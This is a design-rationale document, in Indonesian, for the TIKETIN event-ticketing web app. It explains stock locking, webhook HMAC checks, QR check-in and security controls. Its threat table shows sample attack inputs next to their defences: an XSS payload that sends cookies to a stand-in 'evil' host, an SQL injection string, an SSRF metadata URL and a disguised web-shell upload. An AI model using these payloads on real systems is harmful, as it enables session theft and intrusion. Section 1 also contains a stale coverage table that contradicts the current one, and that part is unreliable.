# Penjelasan Desain TIKETIN

Dokumen ini menjelaskan *kenapa* kodenya ditulis begini, bukan cuma *apa* isinya. Urutannya sama dengan PRD.

---

## 1. Cakupan: semua kebutuhan PRD

| Modul PRD | Status | Implementasi |
|---|---|---|
| Authentication (FR-001..004) | ✅ | Register, login (throttle 5x/menit), logout, **lupa & reset password** (token sekali pakai, berlaku 30 menit) |
| User management + RBAC (FR-005..007) | ✅ | 4 role, CRUD user, filter role/status, aktif/nonaktif akun |
| Event management (FR-008..017) | ✅ | CRUD, upload poster, kategori (**halaman Kategori Event**), publish, arsip (soft delete), pencarian + filter |
| Ticket management (FR-018..025) | ✅ | Harga, kuota, periode jual, maks/order, aktif/nonaktif, sisa stok |
| Booking (FR-026..035) | ✅ | Reservasi stok atomik, batas bayar (default 15 menit, bisa diatur), auto-expire, batal, riwayat |
| Payment (FR-036..044) | ✅ | Gateway **disimulasikan** (alur webhook asli: HMAC, idempotency, log), **konfirmasi manual + verifikasi admin/organizer**, gagal/expired, **bukti transaksi PDF**, **refund** |
| E-Ticket (FR-045..051) | ✅ | Kode unik, QR token acak, halaman tiket, PDF, **kirim via email** (butuh SMTP) |
| QR Validation (FR-052..060) | ✅ | Scan kamera (html5-qrcode) / input manual, check-in atomik, tolak tiket terpakai, rekap kehadiran |
| Reporting (FR-061..068) | ✅ | Daftar acara, penjualan, transaksi pembayaran, pendapatan, per kategori, peserta, kehadiran. Export **PDF (Dompdf)**, **Excel .xlsx (PhpSpreadsheet)**, dan CSV + dashboard Chart.js |
| UI/UX (PRD 9) | ✅ | Design system 9.1, semua halaman 9.2 (termasuk **Profile**) dan 9.3 (termasuk **Event Categories, E-Tickets, Settings**), dashboard admin/organizer/officer 9.4, DataTables |

Yang **tidak** dikerjakan karena memang di luar MVP (PRD 15.2 Future Development): promo/voucher, referral, refund otomatis lewat gateway, WhatsApp, aplikasi mobile, seat plan, dll.

Batasan yang perlu kamu tahu:
- **Payment gateway asli** (Midtrans/Xendit) belum diintegrasikan karena butuh akun sandbox. Penggantinya simulator yang memakai jalur webhook yang sama.
- **Email** baru terkirim kalau SMTP diisi di `.env` (contoh Mailtrap ada di `env.example`). Tanpa SMTP, aplikasi tetap jalan dan error dicatat di log.

---|---|---|
| Authentication (FR-001..003) | ✅ | Register, login, logout. Login dibatasi 5x/menit per IP |
| Lupa password (FR-004) | ❌ | Butuh layanan email. Prioritas Medium |
| User management + RBAC (FR-005..007) | ✅ | 4 role, aktif/nonaktif akun |
| Event management (FR-008..017) | ✅ | CRUD, upload poster, publish, arsip (soft delete), pencarian + filter |
| Ticket management (FR-018..025) | ✅ | Harga, kuota, periode jual, maks/order, aktif/nonaktif, sisa stok |
| Booking (FR-026..035) | ✅ | Reservasi stok atomik, batas bayar 15 menit, auto-expire |
| Payment (FR-036..044) | ✅ (simulasi) | Gateway **disimulasikan**, tapi alur webhook-nya asli: signature HMAC, idempotency, log |
| E-Ticket (FR-045..051) | ✅ kecuali email | QR + PDF. Kirim email (FR-050, Medium) belum |
| QR Validation (FR-052..060) | ✅ | Scan kamera (html5-qrcode) atau input manual, check-in atomik |
| Reporting (FR-061..068) | ✅ | PDF (Dompdf) dan CSV (bisa dibuka Excel), plus dashboard Chart.js |

Excel asli (.xlsx) bisa ditambah pakai PhpSpreadsheet. Saya pilih CSV dulu karena tanpa dependency tambahan dan tetap bisa dibuka di Excel.

---

## 2. Arsitektur: kenapa ada folder `Services/`?

CI4 standarnya MVC. PRD 7.1 minta tambahan **Service Layer**, dan alasannya masuk akal:

```
Request → Filter (auth/role) → Controller → Service → Model / Query Builder → MySQL
                                   ↓
                                 View
```

- **Controller** cuma urus HTTP: ambil input, validasi format, panggil service, lalu redirect atau render view.
- **Service** berisi aturan bisnis: hitung harga, reservasi stok, proses pembayaran, terbitkan tiket, check-in.
- **Model** berisi akses data dan whitelist kolom (`$allowedFields`).

Contoh manfaatnya: `BookingService::expireOverdue()` dipanggil dari **dua tempat**, yaitu command CLI `php spark bookings:expire` (cron) dan controller (lazy expire). Kalau logikanya ditaruh di controller, command CLI nggak bisa pakai ulang. Service juga gampang di-unit-test (lihat `tests/unit/BookingServiceTest.php`).

---

## 3. Database

13 tabel persis seperti PRD 8. Beberapa keputusan penting:

| Keputusan | Alasan |
|---|---|
| `booking_items.unit_price` menyimpan **snapshot** harga | Kalau organizer menaikkan harga besok, transaksi lama tetap benar |
| `events` pakai **soft delete** (`deleted_at`) | Event yang sudah punya transaksi tidak boleh hilang dari laporan. "Hapus" = arsip |
| Unique index: `email`, `booking_code`, `ticket_code`, `qr_token`, `payment_reference`, `gateway_event_id` | Integritas data + dasar idempotency webhook |
| Index `(status, expired_at)` di `bookings` | Query job expire jadi cepat |
| FK `ON DELETE RESTRICT` untuk data transaksi | Mencegah data induk terhapus selagi masih dipakai transaksi |
| Uang pakai `DECIMAL(12,2)`, dihitung sebagai integer rupiah di PHP | `FLOAT` bisa menghasilkan 0.1 + 0.2 = 0.30000000000000004 |

### Stok: inti masalahnya adalah *race condition*

Rumus PRD: `Available = quota − reserved_qty − sold_qty`.

**Cara yang salah** (sering dipakai di tugas kuliah):

```php
$tc = $model->find($id);                       // 1. baca stok: sisa 1
if ($tc['quota'] - $tc['sold'] >= $qty) {       // 2. cek
    $model->update($id, ['sold' => $tc['sold'] + $qty]); // 3. tulis
}
```

Kalau dua user klik "Pesan" di milidetik yang sama, dua-duanya membaca "sisa 1" di langkah 1, dua-duanya lolos cek, dan tiket jadi **oversold**. Ini disebut celah *TOCTOU* (time-of-check to time-of-use).

**Cara yang dipakai** (`BookingService::create`):

```sql
UPDATE ticket_categories
   SET reserved_qty = reserved_qty + ?
 WHERE id = ? AND status = 'active'
   AND quota >= reserved_qty + sold_qty + ?
```

Cek dan update terjadi dalam **satu statement**. MySQL mengunci baris itu, jadi request kedua menunggu, lalu kondisinya gagal dan `affectedRows() = 0`, sehingga booking ditolak. Semuanya dibungkus database transaction: kalau satu kategori gagal, kategori lain ikut di-rollback.

Detail kecil: kondisinya ditulis `quota >= reserved + sold + ?`, bukan `quota - reserved - sold >= ?`, karena kolomnya `UNSIGNED`. Pengurangan yang hasilnya negatif bikin MySQL error *out of range*.

Siklus stok:

```
Booking dibuat      → reserved += qty
Bayar sukses        → reserved -= qty, sold += qty
Expired / batal     → reserved -= qty
```

Untuk proses yang perlu baca dulu baru putuskan (pembayaran, expire), dipakai `SELECT ... FOR UPDATE` supaya webhook bayar dan job expire tidak saling tabrak di booking yang sama.

---

## 4. Alur pembayaran dan webhook

Belum ada payment gateway asli, jadi saya buat **simulator** (`/payment-sim/{ref}`). Yang penting, simulator ini **tidak** langsung mengubah status ke Paid. Ia membuat payload JSON, menandatanganinya dengan HMAC, lalu mengirimnya ke `PaymentService::handleNotification()`, fungsi yang **sama** dengan yang dipanggil `POST /webhooks/payment`. Jadi kalau nanti diganti Midtrans/Xendit, yang berubah cuma format payload dan cara hitung signature.

Pemeriksaan di `handleNotification` (PRD 11.5):

1. **Signature HMAC-SHA256** dibandingkan pakai `hash_equals()`. Perbandingan biasa (`==`) bisa bocor lewat *timing attack*.
2. **Idempotency**: `gateway_event_id` unik di `payment_logs`. Gateway biasanya mengirim ulang notifikasi kalau tidak dapat respons 200, dan tanpa idempotency tiket bisa terbit dua kali.
3. **Nominal dicocokkan** dengan `bookings.total_amount` di database.
4. **Transisi status harus sah**: hanya `Pending` yang belum expired yang boleh jadi `Paid`.
5. **Semua callback dicatat**, termasuk yang signature-nya salah (pakai ID acak supaya penyerang tidak bisa "menduduki" event_id asli).

Kenapa webhook dikecualikan dari CSRF (`Config/Filters.php`)? Webhook dipanggil oleh **server gateway**, bukan browser user, jadi tidak punya token CSRF dan cookie sesi. Penggantinya adalah signature HMAC.

---

## 5. E-ticket dan QR

- Isi QR **hanya** `qr_token`: 32 byte acak dari `random_bytes()` (64 karakter hex, 256 bit). Bukan ID atau nomor urut, jadi tidak bisa ditebak (PRD 11.4).
- Semua data lain (nama, event, status) dicek di server saat scan.
- Check-in pakai UPDATE bersyarat yang sama seperti stok:
  ```sql
  UPDATE e_tickets SET status = 'Used' WHERE id = ? AND status = 'Valid'
  ```
  Kalau dua petugas scan tiket yang sama bersamaan, cuma satu yang `affectedRows = 1`.
- Petugas hanya bisa check-in di event yang ditugaskan (`event_officers`), dan tiket untuk event lain ditolak.

---

## 6. Catatan keamanan (penting buat cyber security kamu)

| Ancaman | Contoh serangan | Pencegahan di kode |
|---|---|---|
| **SQL Injection** | input `' OR 1=1 --` di pencarian | Query Builder + parameter binding `?`. Tidak ada input user yang digabung langsung ke string SQL |
| **XSS** | nama event `<script>fetch('//evil?c='+document.cookie)</script>` | `esc()` di **semua** output view; `nl2br(esc())` (escape dulu); `json_encode(..., JSON_HEX_TAG...)` di dalam `<script>`; hasil scan ditampilkan pakai `textContent` |
| **CSRF** | situs lain diam-diam submit form "batalkan booking" | Filter `csrf` global + `csrf_field()` di setiap form. Logout juga POST |
| **IDOR** | ganti URL `/customer/tickets/ET-AAA` jadi milik orang lain | Setiap query data customer disaring `user_id = session`; organizer disaring `organizer_id` (`EventModel::accessibleBy`). Hasilnya 404, bukan 403, supaya keberadaan data tidak bocor |
| **Broken access control** | customer akses `/admin/users` | `RoleFilter` di route group; auto-routing **dimatikan** |
| **Mass assignment** | register sambil kirim `role_id=1` | `role_id` di-hardcode 4; Model pakai `$allowedFields`. *Sudah dites: tetap jadi customer* |
| **Price tampering** | ubah harga di DevTools | Harga & total **selalu** dihitung ulang dari database |
| **Upload web shell** | upload `shell.php` dengan Content-Type `image/png` | Validasi `is_image` + `mime_in` (deteksi server), ekstensi dari whitelist MIME, nama acak, `.htaccess` larang eksekusi script di `uploads/` |
| **Brute force login** | coba ribuan password | Throttler 5x/menit/IP, pesan error generik (tidak bocorkan email terdaftar) |
| **Session fixation** | penyerang menanam session ID sebelum korban login | `session()->regenerate(true)` setelah login |
| **Password bocor** | database ter-dump | `password_hash()` (bcrypt) + `password_needs_rehash()` |
| **Webhook palsu / replay** | kirim `{"status":"paid"}` sendiri | HMAC + `hash_equals` + idempotency + cek nominal |
| **CSV/Formula injection** | nama peserta `=HYPERLINK(...)` dibuka admin di Excel | CSV: sel yang diawali `= + - @` diberi prefix `'`. Excel: teks ditulis dengan `setCellValueExplicit(..., TYPE_STRING)` sehingga tidak pernah dianggap formula |
| **Reset password dibajak** | token reset bocor dari database | Yang disimpan hanya `sha256(token)`, token berlaku 30 menit dan sekali pakai, pesan "email terkirim" sama untuk email terdaftar/tidak |
| **Ganti password lewat sesi curian** | | Ubah password di Profil wajib memasukkan password lama |
| **Secret bisa diubah dari web** | admin dibobol lalu mengganti secret webhook | Menu Pengaturan hanya untuk nilai bisnis (biaya admin, batas bayar). Secret tetap di `.env` |
| **Ketergantungan CDN** | CDN diretas / disusupi script | Semua aset JS/CSS disimpan lokal di `public/assets/vendor` |
| **SSRF via PDF** | HTML berisi `<img src="http://169.254.169.254/...">` | Dompdf `isRemoteEnabled = false` |
| **Clickjacking/MIME sniffing** | | Filter `secureheaders` aktif (X-Frame-Options, X-Content-Type-Options, dll) |

### 🐞 Bug kedua: komentar yang memotong `<script>`

Di dashboard admin sempat muncul potongan kode JavaScript sebagai teks. Penyebabnya komentar JS yang berisi teks tag penutup script. HTML parser tidak tahu itu komentar, jadi tag script dianggap selesai di situ. Mekanismenya **sama persis dengan XSS** lewat injeksi tag penutup script, makanya data dari database yang dimasukkan ke `<script>` wajib di-encode dengan `JSON_HEX_TAG`.

### 🐞 Bug yang saya temukan sendiri waktu testing

Versi pertama validasi poster ditulis begini:

```php
'poster' => 'if_exist|is_image[poster]|mime_in[poster,...]|max_size[poster,2048]'
```

Lalu saya tes upload `shell.php` dengan header `image/png`, dan **file itu lolos** dan tersimpan sebagai `xxxx.php` di `public/uploads/`. Penyebabnya:

1. `if_exist` mengecek field di **data POST**, padahal file ada di `$_FILES`. Akibatnya CI menganggap field tidak ada dan **semua rule setelahnya dilewati**.
2. `getRandomName()` memakai ekstensi hasil tebakan MIME. Karena isinya PHP, ekstensinya jadi `.php`.

Perbaikannya (`Admin/EventController::posterIsInvalid()` dan `storePoster()`): file divalidasi terpisah **hanya kalau memang ada upload**, lalu ekstensi diambil dari whitelist `image/jpeg → jpg` dan seterusnya. Setelah fix, saya tes ulang: `shell.php` dan `shell.php.png` ditolak, PNG asli diterima.

Pelajarannya: **validasi upload wajib dites pakai file jahat**, jangan cuma file yang benar. Ini juga contoh kenapa *defense in depth* penting. Kalau validasinya gagal, `.htaccess` di folder uploads masih mencegah file `.php` dieksekusi di Apache (tapi tidak di `php spark serve`!).

### Yang masih perlu ditambah untuk produksi

- HTTPS wajib (NFR-003). Set `app.forceGlobalSecureRequests = true` dan cookie `secure`.
- Content-Security-Policy (CSP). Aset sudah lokal, tinggal memindahkan script inline ke file .js lalu aktifkan CSP `script-src 'self'`.
- Refund otomatis kalau uang masuk setelah booking expired (sekarang dikembalikan sebagai HTTP 409 + tercatat di log).
- Data peserta per tiket (sekarang semua tiket dalam satu booking memakai nama pemesan).

---

## 7. Hasil pengujian yang sudah saya jalankan

| Skenario (UAT/Security PRD 12) | Hasil |
|---|---|
| Register → login → pesan 2 VIP → total Rp505.000 | ✅ |
| Bayar (simulator) → Paid, reserved→sold, 2 e-ticket + QR, PDF terunduh | ✅ |
| Scan tiket valid → berhasil; scan ulang → "SUDAH DIGUNAKAN" | ✅ |
| Scan tiket di event yang salah / token SQLi `' OR 1=1 --` | ✅ ditolak |
| POST tanpa CSRF token | ✅ 403 |
| Officer buka `/admin/dashboard`, organizer buka `/admin/users` | ✅ 403 |
| Organizer edit event milik admin | ✅ 404 |
| Customer lain buka booking/tiket milik orang (IDOR) | ✅ 404 |
| Register dengan `role_id=1` | ✅ tetap customer |
| Webhook tanpa signature | ✅ 401 |
| Webhook dobel / replay | ✅ tiket tidak terbit dua kali |
| 10 request booking (2 tiket @) ke stok sisa 8 | ✅ tepat 4 sukses, stok 0, tidak minus |
| Booking lewat batas waktu → `php spark bookings:expire` | ✅ Expired, stok kembali |
| Upload `shell.php` disamarkan sebagai PNG | ✅ ditolak (setelah fix) |
| Unit test `calculateTotal`, HMAC, payload rusak, format token QR | ✅ 7 test lulus |
| Konfirmasi manual → organizer verifikasi → Paid + e-ticket; customer coba verifikasi | ✅ / ditolak 403 |
| Refund → Refunded, tiket Cancelled, stok terjual kembali | ✅ |
| Lupa password → reset → token tidak bisa dipakai ulang | ✅ |
| Ubah password dengan password lama salah | ✅ ditolak |
| Hapus kategori yang masih dipakai event | ✅ ditolak |
| Organizer buka Kategori/Pengaturan | ✅ 403 |
| Export Excel .xlsx / PDF / CSV | ✅ |

Catatan jujur: tes 10 request di atas jalan di `php spark serve` yang memproses request satu per satu, jadi itu membuktikan logika stoknya benar, tapi belum membuktikan konkurensi sungguhan. Perlindungan konkurensinya datang dari UPDATE bersyarat + row lock MySQL, dan bisa kamu tes di Apache/Nginx pakai `ab` atau `k6`.

---

## 8. Ide pengembangan untuk portofolio

- **Data**: export tabel transaksi ke data warehouse kecil (mis. DuckDB/BigQuery sandbox), lalu bikin dashboard penjualan per jam/kategori di Looker Studio atau Metabase. Bisa juga analisis *conversion funnel* (lihat event → booking → paid → hadir).
- **Security**: tulis laporan pentest mini untuk app ini (OWASP Top 10 checklist), coba scan pakai OWASP ZAP, dan dokumentasikan temuan + fix seperti bug upload di atas. Ini bagus untuk portofolio dan latihan lomba CTF/GEMASTIK kategori keamanan siber.

## Update UI: mengikuti mockup Landing Page di soal

- Tema diganti ke ungu/indigo + aksen kuning seperti gambar "Landing Page TIKETIN: Temukan Event Favoritmu" (variabel CSS di `public/assets/css/tiketin.css`, termasuk override `--bs-primary` supaya semua komponen Bootstrap ikut).
- Navbar putih: logo, menu Beranda / Event / Kategori (dropdown) / Cara Beli / Bantuan, ikon cari, tombol Masuk (outline) dan Daftar (solid).
- Hero gradient ungu dengan badge, judul "Event Favoritmu" kuning, 2 tombol, 3 fitur (Cepat & Mudah, Aman & Terpercaya, E-Tiket QR), ilustrasi HP + kartu tiket (CSS murni, tanpa gambar eksternal), dan wave di bawahnya.
- Event Populer: pill filter kategori horizontal + 4 kartu per baris (foto dengan judul overlay, badge Populer/Baru, tombol favorit, tanggal "Sab, 12 Apr 2026", lokasi, "Mulai dari", Beli Tiket).
- Kotak pencarian tetap ada (wajib di PRD 9.2), ditaruh menempel di bawah hero supaya hero tetap sama dengan mockup.
- Section "Cara Beli Tiket" berisi 6 langkah dari gambar "Alur Customer" dan section "Bantuan" (FAQ).
- Favorit (ikon hati) hanya disimpan di localStorage browser, tidak dikirim ke server.
